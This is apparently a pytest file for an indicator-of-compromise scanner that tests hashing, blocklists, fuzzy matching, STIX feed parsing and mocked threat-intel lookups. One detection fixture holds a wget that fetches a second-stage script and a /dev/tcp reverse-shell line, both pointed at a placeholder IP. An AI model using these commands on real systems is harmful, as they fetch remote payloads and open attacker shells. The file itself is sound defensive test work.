from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from raksa_iocscan.hash_engine import (
    HashEngineError,
    OnlineIntelConfig,
    compute_bytes_hashes,
    compute_file_hashes,
    compute_fuzzy_hash,
    evaluate_file_hashes,
    evaluate_variant_hashes,
    fuzzy_similarity,
    generate_hash_manifest,
    load_allowlist,
    load_hash_database,
    validate_intel_url,
)
from raksa_iocscan.static_analyzer import compute_pe_imphash
from raksa_iocscan.ioc_extractor import (
    evaluate_observables,
    extract_observables,
    load_ioc_feed,
)


def test_streaming_hashes_db_and_allowlist(tmp_path) -> None:
    sample = tmp_path / "sample.bin"
    payload = b"RAKSATEST" * 20000  # ~180 KiB multi-chunk read
    sample.write_bytes(payload)

    hashes = compute_file_hashes(sample, chunk_size=4096)
    mem_hashes = compute_bytes_hashes(payload)
    assert hashes.sha256 == mem_hashes.sha256
    assert hashes.sha1 == mem_hashes.sha1
    assert hashes.md5 == mem_hashes.md5
    assert hashes.size == len(payload)

    db_file = tmp_path / "hashes.json"
    db_file.write_text(
        json.dumps(
            {
                "blocklist": [
                    {"sha256": hashes.sha256, "label": "SyntheticTestSample", "severity": "critical"}
                ]
            }
        ),
        encoding="utf-8",
    )
    db = load_hash_database(db_file)

    other_dir = tmp_path / "clean_dir"
    other_dir.mkdir()
    (other_dir / "keep.txt").write_text("safe", encoding="utf-8")
    manifest_file = tmp_path / "allowlist.json"
    generate_hash_manifest(other_dir, manifest_file)
    allowlist = load_allowlist(manifest_file)

    hits = evaluate_file_hashes(
        hashes,
        target_uri=f"file://{sample}",
        rel_path="sample.bin",
        hash_db=db,
        allowlist=allowlist,
    )
    rule_ids = {f.rule_id for f in hits}
    assert "IOC-001" in rule_ids
    assert "IOC-003" in rule_ids


def test_cached_online_hash_lookup(tmp_path) -> None:
    calls = {"count": 0}
    target_hash = compute_bytes_hashes(b"watchlisted-sample").sha256

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            calls["count"] += 1
            body = json.dumps(
                {"matched": True, "label": "LocalMockFeed", "severity": "high"}
            ).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        url = f"http://127.0.0.1:{server.server_address[1]}/lookup"
        cfg = OnlineIntelConfig(intel_url=url, cache_dir=tmp_path / "cache", timeout=2.0)

        first = evaluate_file_hashes(
            compute_bytes_hashes(b"watchlisted-sample"),
            target_uri="file://watch.bin",
            online_intel=cfg,
        )
        second = evaluate_file_hashes(
            compute_bytes_hashes(b"watchlisted-sample"),
            target_uri="file://watch.bin",
            online_intel=cfg,
        )
        assert len(first) == 1 and first[0].rule_id == "IOC-002"
        assert len(second) == 1
        assert calls["count"] == 1  # served from TTL disk cache on second query
    finally:
        server.shutdown()
        server.server_close()

    with pytest.raises(HashEngineError, match="HTTPS required"):
        validate_intel_url("http://untrusted.example.com/intel")


def test_ioc_extractor_stix_and_behavioral_zero_fp(tmp_path) -> None:
    stix_bundle = {
        "type": "bundle",
        "id": "bundle--11111111-1111-4111-8111-111111111111",
        "objects": [
            {
                "type": "indicator",
                "name": "C2TestIP",
                "pattern": "[ipv4-addr:value = '198.51.100.77']",
            },
            {
                "type": "indicator",
                "name": "C2TestDomain",
                "pattern": "[domain-name:value = 'c2.example.invalid']",
            },
        ],
    }
    feed_path = tmp_path / "stix.json"
    feed_path.write_text(json.dumps(stix_bundle), encoding="utf-8")
    feed = load_ioc_feed(feed_path)

    sample_text = (
        "connect hxxp://c2[.]example[.]invalid/beacon\n"
        "fallback_ip=198.51.100.77\n"
        "wget http://198.51.100.77/stage2.sh\n"
        "exec 5<>/dev/tcp/198.51.100.77/4444\n"
    )
    hits = evaluate_observables(sample_text, target_uri="file://dropper.txt", feed=feed)
    rule_ids = {f.rule_id for f in hits}
    assert {"IOC-301", "IOC-302", "IOC-303", "IOC-304"} <= rule_ids

    # Version numbers and source code filenames must NOT produce IP/domain/behavioral hits.
    benign = "app.py config.json version 1.2.3.4 localhost 127.0.0.1 private 192.168.1.5\n"
    obs = extract_observables(benign)
    assert obs.ips == []
    assert obs.domains == []
    assert evaluate_observables(benign, target_uri="file://clean.txt", feed=feed) == []


def test_imphash_fuzzy_variant_and_builtin_online_providers(tmp_path) -> None:
    import hashlib

    imp = compute_pe_imphash(["KERNEL32.dll!VirtualAllocEx", "ADVAPI32.DLL!RegSetValueExA"])
    expected_imp = hashlib.md5(b"kernel32.virtualallocex,advapi32.regsetvalueexa").hexdigest()
    assert imp == expected_imp

    # Fuzzy rolling-chunk similarity survives minor mid-payload mutations
    base_buf = b"".join(
        hashlib.sha256(f"block-{i}".encode("ascii")).digest() for i in range(256)
    )  # 8192 bytes pseudo-realistic
    mutated_buf = bytearray(base_buf)
    mutated_buf[4000:4024] = b"X" * 24
    fz_base = compute_fuzzy_hash(base_buf)
    fz_mut = compute_fuzzy_hash(bytes(mutated_buf))
    sim = fuzzy_similarity(fz_base, fz_mut)
    assert sim >= 75

    unrelated_buf = b"".join(
        hashlib.sha256(f"other-{i}".encode("ascii")).digest() for i in range(256)
    )
    assert fuzzy_similarity(fz_base, compute_fuzzy_hash(unrelated_buf)) < 25

    db_file = tmp_path / "variants.json"
    db_file.write_text(
        json.dumps(
            {
                "imphashes": {imp: {"label": "TestLoaderFamily", "severity": "medium"}},
                "fuzzy_hashes": [{"fuzzy_hash": fz_base, "label": "MutatedDropper", "severity": "high"}],
            }
        ),
        encoding="utf-8",
    )
    db = load_hash_database(db_file)
    variant_hits = evaluate_variant_hashes(
        imphash=imp,
        fuzzy_hash=fz_mut,
        target_uri="file://variant.exe",
        hash_db=db,
        min_similarity=70,
    )
    assert [f.rule_id for f in variant_hits] == ["IOC-004", "IOC-004"]

    class ProviderHandler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            length = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(length).decode("utf-8", errors="ignore")
            if "get_info" in body:
                resp = {"query_status": "ok", "data": [{"signature": "SyntheticBazaarFamily"}]}
            elif "search_hash" in body:
                resp = {"query_status": "ok", "data": [{"malware_printable": "SyntheticThreatFox"}]}
            else:
                resp = {"query_status": "hash_not_found"}
            raw = json.dumps(resp).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_GET(self) -> None:
            raw = json.dumps({"FileName": "notepad.exe", "SHA-256": "a" * 64}).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), ProviderHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        base = f"http://127.0.0.1:{server.server_address[1]}"
        sample_h = compute_bytes_hashes(b"sample-intel-check")

        mb_hits = evaluate_file_hashes(
            sample_h,
            target_uri="file://mb.exe",
            online_intel=OnlineIntelConfig(intel_url=f"{base}/api/v1/", provider="malwarebazaar", no_cache=True),
        )
        assert len(mb_hits) == 1 and mb_hits[0].evidence["label"] == "SyntheticBazaarFamily"

        tf_hits = evaluate_file_hashes(
            sample_h,
            target_uri="file://tf.exe",
            online_intel=OnlineIntelConfig(intel_url=f"{base}/api/v1/", provider="threatfox", no_cache=True),
        )
        assert len(tf_hits) == 1 and tf_hits[0].evidence["label"] == "SyntheticThreatFox"

        # CIRCL NSRL match marks artifact known-good -> suppresses IOC-003 allowlist miss without IOC-002 FP!
        allow_file = tmp_path / "empty_allowlist.json"
        allow_file.write_text('{"files": {}}', encoding="utf-8")
        nsrl_hits = evaluate_file_hashes(
            sample_h,
            target_uri="file://notepad.exe",
            allowlist=load_allowlist(allow_file),
            online_intel=OnlineIntelConfig(intel_url=f"{base}/lookup/sha256/", provider="circl-nsrl", no_cache=True),
        )
        assert nsrl_hits == []
    finally:
        server.shutdown()
        server.server_close()
